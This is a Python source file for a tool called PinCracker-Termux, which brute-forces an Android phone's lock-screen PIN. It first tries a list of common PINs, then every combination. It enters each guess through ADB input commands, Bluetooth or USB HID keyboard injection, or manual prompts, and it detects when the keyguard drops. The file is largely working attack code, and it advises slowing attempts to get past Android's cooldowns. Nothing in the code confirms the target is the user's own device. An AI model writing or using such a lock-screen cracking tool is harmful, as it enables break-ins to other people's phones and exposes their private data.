#!/usr/bin/env python3
"""PinCracker-Termux: single-file, offline, resumable PIN recovery for Termux.

Runs on your primary Android phone and tests numeric PINs against your own
secondary phone over USB OTG. Works with USB Debugging ON (ADB), OFF (Bluetooth
HID / USB HID bridge), or with no hardware at all (manual-assisted).

Everything lives in this one file so it cannot break due to import paths when
cloned into an arbitrary directory on Termux. Only the terminal UI (rich),
serial bridge (pyserial), and Bluetooth HID (bleak) are optional.
"""

from __future__ import annotations

import argparse
import asyncio
import json
import os
import re
import shutil
import subprocess
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Any, Iterable, Optional

# ===== CONFIG =====

APP_NAME = "PinCracker-Termux"
VERSION = "3.0.0"
LENGTHS = (4, 6, 8)
MODES = ("auto", "adb", "ble-hid", "usb-hid", "manual")

STATE_DIR = Path("state")
LOGS_DIR = Path("logs")
STATE_FILE = STATE_DIR / "session.json"
LOG_FILE = LOGS_DIR / "attempts.jsonl"
DRY_LOG_FILE = LOGS_DIR / "dry-run.jsonl"

DEFAULT_DELAY = 1.2
DEFAULT_STRATEGY = "full"
ADB_TIMEOUT = 8.0
ADB_RETRIES = 3
ADB_BACKOFF = 1.0
CLEAR_KEY_COUNT = 16
KEYCODE_WAKEUP = 224
KEYCODE_POWER = 26
KEYCODE_ENTER = 66
KEYCODE_DPAD_CENTER = 23
KEYCODE_DEL = 67
KEYGUARD_MARKERS = ("keyguard", "notification shade", "notificationshade",
                    "lockscreen", "lock_screen", "statusbar")
SERIAL_BAUD = 115200
BLE_HID_SERVICE = "00001812-0000-1000-8000-00805f9b34fb"
BLE_HID_REPORT = "00002a4d-0000-1000-8000-00805f9b34fb"
BLE_HID_PROTOCOL = "00002a4e-0000-1000-8000-00805f9b34fb"
HID_DIGITS = {"0": 0x27, "1": 0x1E, "2": 0x1F, "3": 0x20, "4": 0x21,
              "5": 0x22, "6": 0x23, "7": 0x24, "8": 0x25, "9": 0x26}
HID_ENTER = 0x28
HID_BACKSPACE = 0x2A
LOCKOUT_WARN_EVERY = 5

# Category justification (why humans actually choose these PINs):
#   repeated       - minimum memory load ("0000", "121212", "11111111")
#   sequential     - easy finger runs ("1234", "4321", "12345678")
#   keypad-pattern - geometric shapes on the 3x4 keypad ("2580", "8520")
#   date-based     - birth years and MMDD / YYYYMMDD anniversaries ("1998")
COMMON_PINS: dict[int, dict[str, list[str]]] = {
    4: {
        "repeated": ["0000", "1111", "2222", "3333", "4444", "5555", "6666",
                     "7777", "8888", "9999", "1212", "0101", "1010", "2323",
                     "1122", "1001", "1314"],
        "sequential": ["1234", "4321", "1112", "1231", "0123", "1345", "2345"],
        "keypad-pattern": ["2580", "8520", "1004", "1357", "2468", "8642", "7531",
                           "1379", "9753", "0369"],
        "date-based": ["1998", "2000", "2024", "1987", "1995", "1990", "1999",
                       "2001", "2010", "2015", "2020"],
    },
    6: {
        "repeated": ["000000", "111111", "696969", "121212", "101010", "202020",
                     "191919", "232323", "222222", "333333", "123123", "010101"],
        "sequential": ["123456", "654321", "112233", "123321", "161718", "010203"],
        "keypad-pattern": ["258080", "111222", "222333", "456456", "135790",
                           "159753", "246810"],
        "date-based": ["199001", "199801", "200001", "202401", "010198", "010100"],
    },
    8: {
        "repeated": ["00000000", "11111111", "12121212", "20202020", "10101010",
                     "22222222", "99999999", "11223344"],
        "sequential": ["12345678", "87654321", "12341234", "11122233", "12344321"],
        "keypad-pattern": ["25802580", "85208520", "13572468", "24681357"],
        "date-based": ["19981998", "19051905", "20002000", "20242024", "01011998",
                       "01012024"],
    },
}

# Optional dependencies — the app works even when none of these are installed.
try:
    from rich.console import Console
    from rich.panel import Panel
    from rich.progress import BarColumn, Progress, TaskProgressColumn, TextColumn, TimeElapsedColumn
    from rich.table import Table
    from rich.text import Text
    HAS_RICH = True
except ImportError:
    HAS_RICH = False

try:
    import serial
    from serial.tools import list_ports
except ImportError:
    serial = None
    list_ports = None

try:
    from bleak import BleakClient, BleakScanner
except ImportError:
    BleakClient = None
    BleakScanner = None

try:
    import bluetooth as pybluez
except ImportError:
    pybluez = None


def now_iso() -> str:
    """Return the current UTC time as an ISO-8601 string."""
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%S%z")


def format_duration(seconds: float) -> str:
    """Format a duration in seconds as a short human-readable string."""
    seconds = max(0.0, seconds)
    if seconds < 60:
        return f"{seconds:.0f}s"
    mins, secs = divmod(int(seconds), 60)
    hours, mins = divmod(mins, 60)
    days, hours = divmod(hours, 24)
    if days:
        return f"{days}d {hours}h"
    if hours:
        return f"{hours}h {mins}m"
    return f"{mins}m {secs}s"


def dictionary_pins(length: int) -> list[str]:
    """Return deduplicated Phase A candidates in category order."""
    seen: set[str] = set()
    pins: list[str] = []
    for category in ("repeated", "sequential", "keypad-pattern", "date-based"):
        for pin in COMMON_PINS.get(length, {}).get(category, []):
            if len(pin) == length and pin.isdigit() and pin not in seen:
                seen.add(pin)
                pins.append(pin)
    return pins


def pin_at(index: int, length: int) -> str:
    """Map exhaustive index ``index`` to its zero-padded ``length``-digit PIN.

    f"{i:0{n}d}" is a bijection from [0, 10**n) onto all n-digit strings, so
    every combination is reachable exactly once and resume is O(1).
    """
    if not 0 <= index < 10 ** length:
        raise IndexError(f"Index {index} out of range for {length} digits")
    return f"{index:0{length}d}"


# ===== UI =====


class BaseUI:
    """Common interface so the engine never cares whether rich is installed."""

    name = "base"

    def banner(self) -> None:
        """Print the application title."""

    def say(self, text: str, style: str = "info") -> None:
        """Print a single styled line."""
        print(text, flush=True)

    def panel(self, title: str, lines: Iterable[str], style: str = "info") -> None:
        """Print a bordered block of lines."""
        print(f"--- {title} ---")
        for line in lines:
            print("  " + line)
        print(flush=True)

    def table(self, title: str, headers: list[str], rows: list[list[str]]) -> None:
        """Print a compact aligned table."""
        widths = [max(len(str(h)), *(len(str(r[i])) for r in rows))
                  for i, h in enumerate(headers)] if rows else [len(h) for h in headers]
        print(f"--- {title} ---")
        print("  " + "  ".join(str(h).ljust(widths[i]) for i, h in enumerate(headers)))
        for row in rows:
            print("  " + "  ".join(str(c).ljust(widths[i]) for i, c in enumerate(row)))
        print(flush=True)

    def progress_start(self, total: int, done: int = 0, label: str = "") -> None:
        """Begin progress reporting."""

    def progress_update(self, done: int, total: int, label: str,
                        pin: str, eta: float) -> None:
        """Update progress reporting."""

    def progress_stop(self) -> None:
        """Finish progress reporting."""

    def ask(self, prompt: str, default: str = "", eof_raises: bool = False) -> str:
        """Prompt the user; return ``default`` on empty input or EOF.

        Ctrl+C always propagates as KeyboardInterrupt so the engine can save.
        """
        try:
            answer = input(prompt).strip()
        except EOFError:
            if eof_raises:
                raise
            return default
        return answer or default

    def summary(self, found: bool, pin: Optional[str], rows: list[tuple[str, str]]) -> None:
        """Print the final outcome and statistics."""
        self.panel("RUN SUMMARY", [f"{k}: {v}" for k, v in rows],
                   "success" if found else "failure")
        if found:
            self.say(f"SUCCESS! PIN = {pin}", "success")
        else:
            self.say("No match yet — re-run to auto-resume.", "failure")


class PlainUI(BaseUI):
    """Stdlib-only UI used when rich is unavailable or --plain is passed."""

    name = "plain"
    _last_printed = -1

    def banner(self) -> None:
        print("=" * 46)
        print(f"  {APP_NAME} v{VERSION}")
        print("  Single-file · offline · resumable")
        print("=" * 46, flush=True)

    def say(self, text: str, style: str = "info") -> None:
        prefix = {"success": "[OK] ", "failure": "[!] ", "warn": "[!] "}.get(style, "")
        print(prefix + text, flush=True)

    def panel(self, title: str, lines: Iterable[str], style: str = "info") -> None:
        body = list(lines)
        width = max([len(title)] + [len(line) for line in body] + [30]) + 4
        print("+" + "-" * width + "+")
        print("| " + title.center(width - 2) + " |")
        print("|" + "-" * width + "|")
        for line in body:
            print("| " + line.ljust(width - 2) + " |")
        print("+" + "-" * width + "+", flush=True)

    def progress_start(self, total: int, done: int = 0, label: str = "") -> None:
        self._last_printed = done
        self.say(f"Starting: {done}/{total} candidates ({label})")

    def progress_update(self, done: int, total: int, label: str,
                        pin: str, eta: float) -> None:
        if done - self._last_printed >= 20 or done == total:
            self._last_printed = done
            pct = (done / total * 100) if total else 0
            self.say(f"{label} | {done}/{total} ({pct:.1f}%) | PIN {pin} | "
                     f"ETA {format_duration(eta)}")

    def progress_stop(self) -> None:
        print(flush=True)


if HAS_RICH:
    class RichUI(BaseUI):
        """Rich-powered UI with 16-color panels, tables, and a live progress bar."""

        name = "rich"

        def __init__(self) -> None:
            self.console = Console(color_system="standard", highlight=False)
            self.progress: Optional[Progress] = None
            self.task_id: Any = None

        def banner(self) -> None:
            self.console.print(
                Panel(Text(f"{APP_NAME}  v{VERSION}", style="bold white", justify="center"),
                      subtitle="Single-file · offline · resumable",
                      border_style="cyan", width=48)
            )

        def say(self, text: str, style: str = "info") -> None:
            color = {"success": "bold green", "failure": "bold red",
                     "warn": "bold yellow", "mode": "bold magenta"}.get(style, "cyan")
            self.console.print(Text(text, style=color))

        def panel(self, title: str, lines: Iterable[str], style: str = "info") -> None:
            color = {"success": "green", "failure": "red",
                     "warn": "yellow"}.get(style, "cyan")
            self.console.print(Panel("\n".join(lines), title=title,
                                     border_style=color, width=54))

        def table(self, title: str, headers: list[str], rows: list[list[str]]) -> None:
            table = Table(title=title, border_style="cyan", show_lines=False)
            for header in headers:
                table.add_column(header, style="cyan", overflow="fold")
            for row in rows:
                table.add_row(*[str(cell) for cell in row])
            self.console.print(table)

        def progress_start(self, total: int, done: int = 0, label: str = "") -> None:
            self.progress = Progress(
                TextColumn("{task.fields[label]}"),
                BarColumn(bar_width=16),
                TaskProgressColumn(),
                TimeElapsedColumn(),
                console=self.console,
            )
            self.task_id = self.progress.add_task(
                "pin", total=max(1, total), completed=done, label=label or "search"
            )
            self.progress.start()

        def progress_update(self, done: int, total: int, label: str,
                            pin: str, eta: float) -> None:
            if self.progress is not None and self.task_id is not None:
                self.progress.update(
                    self.task_id, completed=done, total=max(1, total),
                    label=f"{label} | {pin} | ETA {format_duration(eta)}"
                )

        def progress_stop(self) -> None:
            if self.progress is not None:
                self.progress.stop()
                self.progress = None

        def ask(self, prompt: str, default: str = "", eof_raises: bool = False) -> str:
            try:
                answer = self.console.input(Text(prompt, style="cyan")).strip()
            except EOFError:
                if eof_raises:
                    raise
                return default
            return answer or default


def make_ui(plain: bool = False) -> BaseUI:
    """Return a RichUI when available, otherwise a stdlib-only PlainUI."""
    if HAS_RICH and not plain:
        return RichUI()
    if plain:
        return PlainUI()
    return PlainUI()


# ===== TRANSPORTS =====


class TransportError(RuntimeError):
    """Raised when a transport cannot be initialised or loses its channel."""


@dataclass(frozen=True)
class Probe:
    """Result of probing one operating mode."""

    mode: str
    ok: bool
    detail: str
    priority: int


class Transport:
    """Base class for all PIN delivery channels."""

    mode = "base"
    title = "Base"
    priority = 0
    can_detect_success = False
    interactive = False

    def probe(self) -> Probe:
        """Return whether this channel is currently usable."""
        return Probe(self.mode, True, "available", self.priority)

    def prepare(self) -> None:
        """Acquire any handles needed before the first attempt."""

    def send_pin(self, pin: str) -> tuple[str, str]:
        """Deliver ``pin`` and return ``(SUCCESS|FAILURE|ERROR, detail)``."""
        raise NotImplementedError

    def close(self) -> None:
        """Release any open handles."""


class AdbTransport(Transport):
    """Mode A: full automation over ``adb shell input`` with focus detection."""

    mode = "adb"
    title = "ADB (USB Debugging ON)"
    priority = 100
    can_detect_success = True

    def __init__(self, adb_path: str = "adb", serial: Optional[str] = None,
                 no_swipe: bool = False, submit_key: int = KEYCODE_ENTER) -> None:
        self.adb_path = adb_path
        self.serial = serial
        self.no_swipe = no_swipe
        self.submit_key = submit_key
        self._swiped = False
        self._consecutive_errors = 0

    def _cmd(self, args: list[str]) -> list[str]:
        cmd = [self.adb_path]
        if self.serial:
            cmd.extend(["-s", self.serial])
        return cmd + args

    def run(self, args: list[str], check: bool = True, retries: int = ADB_RETRIES) -> str:
        """Run adb with exponential backoff on timeouts and disconnects."""
        last = ""
        for attempt in range(retries + 1):
            try:
                proc = subprocess.run(self._cmd(args), capture_output=True,
                                      text=True, timeout=ADB_TIMEOUT, check=False)
            except FileNotFoundError as exc:
                raise TransportError(
                    "adb not found. Run ./install.sh (pkg install android-tools)."
                ) from exc
            except subprocess.TimeoutExpired:
                last = f"adb timed out on {' '.join(args)}"
            else:
                output = (proc.stdout or "") + (proc.stderr or "")
                if proc.returncode == 0:
                    return proc.stdout or ""
                last = output.strip()[:200] or f"adb exit {proc.returncode}"
                transient = any(t in output.lower() for t in (
                    "device not found", "offline", "unauthorized", "transport",
                    "daemon", "connection reset",
                ))
                if not transient:
                    if check:
                        raise TransportError(last)
                    return output
            if attempt < retries:
                time.sleep(ADB_BACKOFF * (2 ** attempt))
        if check:
            raise TransportError(last)
        return last

    def shell(self, command: str, check: bool = True) -> str:
        """Execute ``adb shell <command>``."""
        return self.run(["shell", command], check=check)

    def devices(self) -> list[tuple[str, str]]:
        """Parse ``adb devices`` into ``[(serial, state), ...]``."""
        found: list[tuple[str, str]] = []
        for line in self.run(["devices"]).splitlines()[1:]:
            parts = line.strip().split()
            if len(parts) >= 2:
                found.append((parts[0], parts[1]))
        return found

    def probe(self) -> Probe:
        """Detect an authorized device and explicitly report locked state."""
        try:
            found = self.devices()
            ready = [s for s, st in found if st == "device"]
            if not ready:
                if any(st == "unauthorized" for _, st in found):
                    detail = "UNAUTHORIZED — accept 'Allow USB debugging?' on target"
                else:
                    detail = "no authorized device (USB Debugging may be OFF)"
                return Probe(self.mode, False, detail, self.priority)
            self.serial = self.serial or next((s for s in ready if ":" not in s), ready[0])
            state = self.shell("get-state", check=False).strip()
            if state != "device":
                return Probe(self.mode, False, f"get-state={state or 'unknown'}",
                             self.priority)
            try:
                locked, _ = self._locked(self.shell("dumpsys window", check=False),
                                         self.shell("dumpsys keyguard", check=False))
                status = "authorized, lock screen active" if locked else "authorized"
            except TransportError:
                status = "authorized"
            return Probe(self.mode, True, f"{self.serial} · {status}", self.priority)
        except TransportError as exc:
            return Probe(self.mode, False, str(exc), self.priority)

    @staticmethod
    def _locked(window: str, keyguard: str) -> tuple[bool, str]:
        """Decide whether the keyguard still owns focus."""
        match = re.search(r"isStatusBarKeyguard\s*=\s*(true|false)", window)
        if match:
            if match.group(1) == "false":
                return False, "keyguard not showing"
            return True, "keyguard still showing"
        match = re.search(r"\b(?:isShowing|mShowing)\s*=\s*(true|false)\b", keyguard)
        if match:
            if match.group(1) == "false":
                return False, "keyguard dismissed"
            return True, "keyguard still showing"
        focus = re.search(r"mCurrentFocus=([^\r\n]+)", window)
        if focus:
            text = focus.group(1).lower()
            if any(m in text for m in KEYGUARD_MARKERS) or "com.android.systemui" in text:
                return True, "focus on lock screen"
            return False, f"focus moved to {focus.group(1).strip()}"
        return True, "no non-keyguard focus"

    def _screen_on(self) -> bool:
        power = self.shell("dumpsys power")
        if "mWakefulness=Awake" in power or "mWakefulness=Asleep" in power:
            return "mWakefulness=Awake" in power
        return "mScreenOn=true" in power

    def _wake(self) -> None:
        if self._screen_on():
            return
        self.shell(f"input keyevent {KEYCODE_WAKEUP}")
        time.sleep(0.25)
        if not self._screen_on():
            self.shell(f"input keyevent {KEYCODE_POWER}")
            time.sleep(0.25)
        self._swiped = False

    def prepare(self) -> None:
        """Confirm the authorized device is locked and ready."""
        probe = self.probe()
        if not probe.ok:
            raise TransportError(probe.detail)
        window = self.shell("dumpsys window", check=False)
        keyguard = self.shell("dumpsys keyguard", check=False)
        locked, _ = self._locked(window, keyguard)
        if not locked:
            raise TransportError("Target is already unlocked — no lock screen to test.")
        self._consecutive_errors = 0

    def send_pin(self, pin: str) -> tuple[str, str]:
        """Wake, clear, type, submit, and inspect the keyguard."""
        start = time.monotonic()
        try:
            self._wake()
            if not self.no_swipe and not self._swiped:
                self.shell("input swipe 540 1968 540 528 250")
                self._swiped = True
            self.shell("input keyevent " +
                       " ".join([str(KEYCODE_DEL)] * CLEAR_KEY_COUNT))
            self.shell(f"input text {pin}")
            self.shell(f"input keyevent {self.submit_key}")
            time.sleep(0.35)
            window = self.shell("dumpsys window", check=False)
            keyguard = self.shell("dumpsys keyguard", check=False)
            locked, reason = self._locked(window, keyguard)
            self._consecutive_errors = 0
            return ("FAILURE" if locked else "SUCCESS",
                    f"{reason} ({time.monotonic() - start:.2f}s)")
        except TransportError as exc:
            self._consecutive_errors += 1
            if self._consecutive_errors >= ADB_RETRIES:
                raise
            time.sleep(ADB_BACKOFF * self._consecutive_errors)
            try:
                self.probe()
            except TransportError:
                pass
            return "ERROR", str(exc)


class BleHidTransport(Transport):
    """Mode B: Bluetooth HID keyboard reports (BLE GATT or Classic L2CAP)."""

    mode = "ble-hid"
    title = "Bluetooth HID"
    priority = 70
    can_detect_success = False

    def __init__(self, address: Optional[str] = None,
                 classic: bool = False) -> None:
        self.address = address
        self.classic = classic
        self._client: Any = None
        self._report: Any = None
        self._socket: Any = None

    @staticmethod
    def _report_bytes(keycode: int) -> bytes:
        return bytes([0, 0, keycode, 0, 0, 0, 0, 0])

    def _reports(self, pin: str) -> list[bytes]:
        out: list[bytes] = []
        for _ in range(CLEAR_KEY_COUNT):
            out.extend([self._report_bytes(HID_BACKSPACE), self._report_bytes(0)])
        for digit in pin:
            out.extend([self._report_bytes(HID_DIGITS[digit]), self._report_bytes(0)])
        out.extend([self._report_bytes(HID_ENTER), self._report_bytes(0)])
        return out

    def probe(self) -> Probe:
        """Look for a BLE HID peripheral or a Classic Bluetooth device."""
        if self.classic:
            if pybluez is None:
                return Probe(self.mode, False, "pybluez not installed", self.priority)
            try:
                devices = pybluez.find_devices()
                self.address = self.address or (devices[0][0] if devices else None)
            except Exception as exc:
                return Probe(self.mode, False, f"Classic scan failed: {exc}",
                             self.priority)
            if not self.address:
                return Probe(self.mode, False, "no Classic Bluetooth device found",
                             self.priority)
            return Probe(self.mode, True, f"{self.address} (Classic L2CAP PSM 18)",
                         self.priority)

        if BleakScanner is None:
            return Probe(self.mode, False, "bleak not installed (optional Mode B)",
                         self.priority)
        if self.address:
            return Probe(self.mode, True, f"{self.address} (BLE HID)", self.priority)

        async def scan() -> Optional[str]:
            devices = await BleakScanner.discover(timeout=3.0)
            for device in devices:
                uuids = [str(u).lower() for u in
                         (device.metadata or {}).get("uuids", [])]
                if BLE_HID_SERVICE.lower() in uuids:
                    return device.address
            return None

        try:
            found = asyncio.run(scan())
        except Exception as exc:
            return Probe(self.mode, False, f"BLE scan unavailable: {exc}",
                         self.priority)
        self.address = found
        if found:
            return Probe(self.mode, True, f"{found} (BLE HID)", self.priority)
        return Probe(self.mode, False,
                     "no BLE HID bridge found — pair one from the lock screen",
                     self.priority)

    def prepare(self) -> None:
        """Connect to the HID GATT report characteristic or L2CAP channel."""
        probe = self.probe()
        if not probe.ok or not self.address:
            raise TransportError(probe.detail)
        if self.classic:
            try:
                self._socket = pybluez.BluetoothSocket(pybluez.L2CAP)
                self._socket.connect((self.address, 18))
            except Exception as exc:
                raise TransportError(f"L2CAP connect failed: {exc}") from exc
            return

        async def connect() -> Any:
            client = BleakClient(self.address, timeout=8.0)
            await client.connect()
            report = None
            for service in client.services:
                for char in service.characteristics:
                    uuid = str(char.uuid).lower()
                    if BLE_HID_PROTOCOL.lower() in uuid:
                        try:
                            await client.write_gatt_char(char, b"\x00")
                        except Exception:
                            pass
                    if BLE_HID_REPORT.lower() in uuid:
                        report = char.handle if hasattr(char, "handle") else char.uuid
            if report is None:
                await client.disconnect()
                raise TransportError("HID report characteristic 0x2A4D not found.")
            return (client, report)

        try:
            self._client, self._report = asyncio.run(connect())
        except TransportError:
            raise
        except Exception as exc:
            raise TransportError(f"BLE connect failed: {exc}") from exc

    def send_pin(self, pin: str) -> tuple[str, str]:
        """Send the HID key reports for clear + digits + ENTER."""
        try:
            reports = self._reports(pin)
            if self.classic:
                for report in reports:
                    self._socket.send(report)
                    time.sleep(0.02)
            else:
                async def write_all() -> None:
                    for report in reports:
                        await self._client.write_gatt_char(self._report, report)
                        await asyncio.sleep(0.02)
                asyncio.run(write_all())
            return "FAILURE", "Bluetooth HID reports sent — confirm on screen"
        except Exception as exc:
            return "ERROR", str(exc)

    def close(self) -> None:
        if self._client is not None:
            try:
                asyncio.run(self._client.disconnect())
            except Exception:
                pass
            self._client = None
        if self._socket is not None:
            try:
                self._socket.close()
            except Exception:
                pass
            self._socket = None


class UsbHidTransport(Transport):
    """Mode C: Pico/Pro Micro HID keyboard commanded over UART with pyserial."""

    mode = "usb-hid"
    title = "USB HID Bridge (serial)"
    priority = 90
    can_detect_success = False

    def __init__(self, port: Optional[str] = None) -> None:
        self.port = port
        self._handle: Any = None

    def _ports(self) -> list[str]:
        if self.port:
            return [self.port]
        if list_ports is None:
            return []
        found = list(list_ports.comports())
        known = [(0x2E8A, 0x000A), (0x2341, 0x8036), (0x2341, 0x8037)]
        preferred = [p.device for p in found
                     if (p.vid, p.pid) in known]
        others = [p.device for p in found
                  if "ttyACM" in p.device or "ttyUSB" in p.device
                  or "cu.usb" in p.device]
        return list(dict.fromkeys(preferred + others))

    def _command(self, command: str) -> str:
        self._handle.reset_input_buffer()
        self._handle.write((command + "\n").encode("ascii"))
        self._handle.flush()
        return self._handle.readline().decode("utf-8", errors="replace").strip()

    def probe(self) -> Probe:
        """Find a serial bridge that answers PING with PONG."""
        if serial is None:
            return Probe(self.mode, False, "pyserial not installed",
                         self.priority)
        ports = self._ports()
        if not ports:
            return Probe(self.mode, False,
                         "no USB serial bridge found — connect Pico via USB-TTL",
                         self.priority)
        for path in ports:
            try:
                with serial.Serial(path, SERIAL_BAUD, timeout=1.5) as handle:
                    handle.reset_input_buffer()
                    handle.write(b"PING\n")
                    handle.flush()
                    if handle.readline().strip() == b"PONG":
                        self.port = path
                        return Probe(self.mode, True, f"{path} answered PONG",
                                     self.priority)
            except OSError:
                continue
        return Probe(self.mode, False, "serial port(s) did not answer PONG",
                     self.priority)

    def prepare(self) -> None:
        """Open the serial link and verify the firmware handshake."""
        if serial is None:
            raise TransportError("pyserial is required for usb-hid mode.")
        if not self.port:
            probe = self.probe()
            if not probe.ok or not self.port:
                raise TransportError(probe.detail)
        try:
            self._handle = serial.Serial(self.port, SERIAL_BAUD, timeout=2.0)
        except OSError as exc:
            raise TransportError(f"cannot open {self.port}: {exc}") from exc
        if self._command("PING") != "PONG":
            self.close()
            raise TransportError("firmware did not answer PING with PONG")

    def send_pin(self, pin: str) -> tuple[str, str]:
        """Ask the bridge to clear the pad and type the candidate + ENTER."""
        try:
            if self._command("CLEAR") != "OK":
                return "ERROR", "CLEAR command rejected"
            if self._command(f"TYPE:{pin}") != "OK":
                return "ERROR", "TYPE command rejected"
            return "FAILURE", "HID keystrokes sent — confirm on screen"
        except OSError as exc:
            return "ERROR", str(exc)

    def close(self) -> None:
        if self._handle is not None:
            try:
                self._handle.close()
            except OSError:
                pass
            self._handle = None


class ManualTransport(Transport):
    """Mode D: prioritized candidate list with interactive hit/miss tracking."""

    mode = "manual"
    title = "Manual-assisted (no hardware)"
    priority = 10
    can_detect_success = True
    interactive = True

    def __init__(self, ui: BaseUI) -> None:
        self.ui = ui

    def probe(self) -> Probe:
        return Probe(self.mode, True, "always available", self.priority)

    def send_pin(self, pin: str) -> tuple[str, str]:
        """Display the candidate and ask the operator for a verdict."""
        self.ui.say(f">>> TRY PIN: {pin}", "warn")
        try:
            answer = self.ui.ask("    Unlocked? [y/N/q] ", "n", eof_raises=True)
        except EOFError:  # input closed: stop cleanly, state is already saved
            raise KeyboardInterrupt from None
        answer = answer.strip().lower()
        if answer.startswith("q"):
            raise KeyboardInterrupt
        if answer.startswith("y"):
            return "SUCCESS", "operator confirmed"
        return "FAILURE", "operator: miss"


class DryRunTransport(Transport):
    """Simulation transport used by --dry-run to verify logic anywhere."""

    mode = "dry-run"
    title = "Dry run (simulated)"
    priority = 999
    can_detect_success = True

    def __init__(self, success_pin: str) -> None:
        self.success_pin = success_pin

    def probe(self) -> Probe:
        return Probe(self.mode, True, "simulation — no hardware touched",
                     self.priority)

    def send_pin(self, pin: str) -> tuple[str, str]:
        time.sleep(0.01)
        if pin == self.success_pin:
            return "SUCCESS", "simulated unlock"
        return "FAILURE", "simulated miss"


def detect_modes(args: argparse.Namespace, ui: BaseUI) -> list[Probe]:
    """Probe ADB, USB serial HID, and Bluetooth HID; return sorted results."""
    transports: list[Transport] = [
        AdbTransport(adb_path=args.adb_path, serial=args.adb_serial,
                     no_swipe=args.no_swipe, submit_key=args.submit_key),
        UsbHidTransport(port=args.serial_port),
        BleHidTransport(address=args.ble_address, classic=args.bt_classic),
        ManualTransport(ui),
    ]
    probes = [t.probe() for t in transports]
    return sorted(probes, key=lambda p: -p.priority)


def recommend_mode(probes: list[Probe]) -> str:
    """Return the highest-priority available mode (manual is the floor)."""
    for probe in probes:
        if probe.ok:
            return probe.mode
    return "manual"


# ===== ENGINE =====


@dataclass
class Session:
    """Checkpoint written atomically after every single attempt."""

    version: int = 1
    pin_length: int = 4
    strategy: str = DEFAULT_STRATEGY
    delay: float = DEFAULT_DELAY
    mode: str = "auto"
    phase: str = "dictionary"
    phase_index: int = 0
    attempts: int = 0
    consecutive_failures: int = 0
    found_pin: Optional[str] = None
    started_at: str = field(default_factory=now_iso)
    updated_at: str = field(default_factory=now_iso)

    def to_dict(self) -> dict[str, Any]:
        """Return a JSON-serializable dict."""
        return {k: v for k, v in self.__dict__.items()}

    @classmethod
    def from_dict(cls, data: dict[str, Any]) -> "Session":
        """Build a Session from parsed JSON, ignoring unknown keys."""
        allowed = {k: v for k, v in data.items() if k in cls.__dataclass_fields__}
        session = cls(**allowed)
        if session.version != 1 or session.pin_length not in LENGTHS:
            raise ValueError("incompatible session version or PIN length")
        if session.phase not in ("dictionary", "exhaustive", "done"):
            raise ValueError("unknown session phase")
        return session

    def save(self, path: Path = STATE_FILE) -> None:
        """Atomically write the checkpoint."""
        path.parent.mkdir(parents=True, exist_ok=True)
        tmp = path.with_name(path.name + ".tmp")
        with tmp.open("w", encoding="utf-8") as handle:
            json.dump(self.to_dict(), handle, indent=2, sort_keys=True)
        os.replace(tmp, path)

    @classmethod
    def load(cls, path: Path = STATE_FILE) -> Optional["Session"]:
        """Load a session; quarantine a corrupt file instead of crashing."""
        if not path.is_file():
            return None
        try:
            with path.open("r", encoding="utf-8") as handle:
                return cls.from_dict(json.load(handle))
        except (OSError, ValueError, TypeError) as exc:
            backup = path.with_name("session.corrupt." + str(int(time.time())))
            try:
                shutil.move(str(path), str(backup))
            except OSError:
                pass
            print(f"[!] Corrupt session quarantined as {backup.name}: {exc}")
            return None


def log_attempt(path: Path, record: dict[str, Any]) -> None:
    """Append one structured JSONL record, flushed immediately."""
    path.parent.mkdir(parents=True, exist_ok=True)
    with path.open("a", encoding="utf-8") as handle:
        handle.write(json.dumps(record, sort_keys=True) + "\n")
        handle.flush()


def run_search(ui: BaseUI, transport: Transport, session: Session,
               args: argparse.Namespace, state_path: Path,
               log_path: Path) -> tuple[bool, Optional[str], int]:
    """Execute dictionary then exhaustive phases, checkpointing every attempt.

    Returns ``(found, pin, attempts_this_run)`` and raises KeyboardInterrupt
    after saving state so Ctrl+C never loses progress.
    """
    dictionary = dictionary_pins(session.pin_length)
    dict_set = set(dictionary)
    exhaustive_total = 10 ** session.pin_length if session.strategy == "full" else 0
    total = len(dictionary) + exhaustive_total
    start_attempts = session.attempts
    ema = max(0.05, session.delay + 0.4)
    blind = not transport.can_detect_success and not transport.interactive
    errors = 0

    ui.progress_start(total, session.attempts, "Phase A · dictionary")
    try:
        while True:
            if session.phase == "dictionary":
                if session.phase_index >= len(dictionary):
                    if exhaustive_total:
                        session.phase = "exhaustive"
                        session.phase_index = 0
                        continue
                    break
                pin = dictionary[session.phase_index]
                label = "Phase A · dictionary"
            elif session.phase == "exhaustive":
                if session.phase_index >= exhaustive_total:
                    break
                pin = pin_at(session.phase_index, session.pin_length)
                label = "Phase B · exhaustive"
                if pin in dict_set:  # already tried in Phase A — no duplicates
                    session.phase_index += 1
                    continue
            else:
                break

            if args.max_attempts and session.attempts - start_attempts >= args.max_attempts:
                break

            cycle = time.monotonic()
            outcome, detail = transport.send_pin(pin)

            if outcome == "ERROR":
                errors += 1
                ui.say(f"Transport error: {detail}", "warn")
                if errors >= ADB_RETRIES:
                    session.save(state_path)
                    ui.say("Too many consecutive errors. State saved — re-run to resume.",
                           "failure")
                    return False, None, session.attempts - start_attempts
                time.sleep(ADB_BACKOFF * errors)
                continue
            errors = 0

            if blind and outcome == "FAILURE":
                answer = ui.ask(f"  Did {pin} unlock the phone? [y/N] ", "n")
                if answer.strip().lower().startswith("y"):
                    outcome, detail = "SUCCESS", "operator confirmed"

            latency = time.monotonic() - cycle
            session.phase_index += 1
            session.attempts += 1
            session.updated_at = now_iso()
            log_attempt(log_path, {
                "timestamp": now_iso(),
                "mode": transport.mode,
                "phase": session.phase,
                "index": session.phase_index - 1,
                "pin": pin,
                "result": outcome,
                "detail": detail,
                "latency_ms": round(latency * 1000, 1),
            })
            session.save(state_path)

            if outcome == "SUCCESS":
                session.found_pin = pin
                session.phase = "done"
                session.save(state_path)
                ui.progress_update(session.attempts, total, label, pin, 0.0)
                return True, pin, session.attempts - start_attempts

            session.consecutive_failures += 1
            if session.consecutive_failures % LOCKOUT_WARN_EVERY == 0:
                ui.say(f"{session.consecutive_failures} misses in a row — Android may "
                       "now enforce a cooldown. Increase --delay or wait a few minutes.",
                       "warn")
            ema = 0.75 * ema + 0.25 * (latency + session.delay)
            remaining = max(0, total - session.attempts)
            ui.progress_update(session.attempts, total, label, pin, ema * remaining)
            if session.delay > 0 and transport.mode != "dry-run":
                time.sleep(session.delay)
    except KeyboardInterrupt:
        session.save(state_path)
        raise
    finally:
        ui.progress_stop()

